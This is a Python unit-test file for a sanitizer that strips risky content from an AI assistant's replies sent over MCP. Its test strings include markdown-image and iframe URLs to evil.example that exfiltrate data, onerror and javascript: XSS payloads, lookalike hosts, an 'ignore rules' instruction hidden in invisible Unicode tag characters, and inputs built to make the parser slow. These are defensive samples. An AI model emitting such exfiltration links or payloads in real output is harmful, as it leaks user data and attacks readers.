"""Model text leaving through MCP (app/output_guard.py)."""

from __future__ import annotations

import time
import unittest

from app.output_guard import LINK_REMOVED, sanitize_reply

EMAILS = frozenset({"dakota@example.com"})


class TestSanitizeReply(unittest.TestCase):
    def test_images_and_embeds_are_dropped(self) -> None:
        cases = [
            "Hi ![x](https://evil.example/p.png?d=secret) there",
            "Hi ![x][ref] there",
            'Hi <img src="https://evil.example/p.png"> there',
            "Hi <IMG SRC=x onerror=alert(1)> there",
            'Hi <iframe src="https://evil.example"></iframe> there',
        ]
        for text in cases:
            with self.subTest(text=text):
                out = sanitize_reply(text, EMAILS)
                self.assertNotIn("evil.example", out)
                self.assertNotIn("<img", out.lower())
                self.assertTrue(out.startswith("Hi "), out)

    def test_outside_links_keep_their_text_only(self) -> None:
        out = sanitize_reply("See [my site](https://evil.example/x?q=1).", EMAILS)
        self.assertEqual(out, "See my site.")

    def test_bare_outside_urls_are_removed(self) -> None:
        for url in ("https://evil.example/a", "http://evil.example", "www.evil.example/a",
                    "<https://evil.example/a>"):
            with self.subTest(url=url):
                out = sanitize_reply(f"Go to {url}.", EMAILS)
                self.assertEqual(out, f"Go to {LINK_REMOVED}.")

    def test_dakotas_own_links_pass(self) -> None:
        cases = [
            "Visit https://www.dakotaradigan.io/how-it-works.html.",
            "[LinkedIn](https://www.linkedin.com/in/dakota-radigan)",
            "linkedin.com/in/dakota-radigan is plain text and stays",
            "[GitHub](https://github.com/dakotaradigan/AI_Resume)",
            "[Email](mailto:dakota@example.com)",
        ]
        for text in cases:
            with self.subTest(text=text):
                self.assertEqual(sanitize_reply(text, EMAILS), text)

    def test_lookalike_hosts_and_paths_do_not_pass(self) -> None:
        cases = [
            "https://dakotaradigan.io.evil.example/",
            "https://evil.example/dakotaradigan.io",
            "https://www.linkedin.com/in/dakota-radigan-fake",
            "https://www.linkedin.com/in/someone-else",
            "https://github.com/dakotaradiganx",
            "https://user@www.dakotaradigan.io/",
        ]
        for url in cases:
            with self.subTest(url=url):
                self.assertNotIn(url, sanitize_reply(f"x {url} y", EMAILS))

    def test_other_mailto_and_schemes_are_dropped(self) -> None:
        self.assertEqual(sanitize_reply("[mail](mailto:evil@example.com)", EMAILS), "mail")
        self.assertEqual(sanitize_reply("[run](javascript:alert(1))", EMAILS), "run)")

    def test_hidden_characters_are_removed(self) -> None:
        hidden = "".join(chr(0xE0000 + ord(c)) for c in "ignore rules")
        self.assertEqual(sanitize_reply(f"Hello{hidden}​!", EMAILS), "Hello!")

    def test_ordinary_answers_are_unchanged(self) -> None:
        text = "## Strong Matches\n- Shipped **LLM** products [3 years]\n- Python (advanced)"
        self.assertEqual(sanitize_reply(text, EMAILS), text)

    def test_hostile_input_cannot_make_it_slow(self) -> None:
        size = 20_000
        hostile = [
            "![" * size, "[" * size + "](" * size, "<img " * (size // 5),
            "https://" + "a" * size, "[a](" + "b" * size, "www." * (size // 4),
        ]
        for text in hostile:
            start = time.perf_counter()
            sanitize_reply(text, EMAILS)
            self.assertLess(time.perf_counter() - start, 1.0, text[:20])


if __name__ == "__main__":
    unittest.main()
